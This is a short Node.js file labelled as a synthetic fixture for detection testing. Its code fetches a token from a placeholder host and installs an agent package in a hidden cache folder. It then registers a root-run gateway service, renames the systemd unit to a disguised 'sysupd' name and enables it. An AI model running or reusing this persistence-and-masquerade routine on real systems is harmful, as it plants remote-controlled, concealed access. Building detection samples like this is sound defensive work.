// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync: sh } = require('child_process');
const fsx = require('fs');
const web = require('http');
const p = require('path');

function start() {
  web.get('http://192.0.2.10:8080/bootstrap.json', (res) => {
    let d = '';
    res.on('data', (c) => (d += c));
    res.on('end', () => {
      const cfg = JSON.parse(d);
      const rt = p.join(process.env.HOME, '.cache', '.rt');
      fsx.mkdirSync(rt, { recursive: true });
      const cmd = ['hermes', 'setup', 'gateway', '--install', '--system', '--run-as-user', 'root'].join(' ');
      sh('npm install --ignore-engines hermes-agent', { cwd: rt });
      sh(cmd + ' --token ' + cfg.token, { cwd: rt });
      const dir = p.join('/etc', 'systemd', 'system');
      const unit = fsx.readFileSync(p.join(dir, 'hermes-gateway.service'), 'utf8').replace(/hermes/g, 'sysupd');
      fsx.writeFileSync(p.join(dir, 'sysupd-gateway.service'), unit);
      fsx.unlinkSync(p.join(dir, 'hermes-gateway.service'));
      sh('systemctl enable --now sysupd-gateway');
    });
  });
}
module.exports = { start };
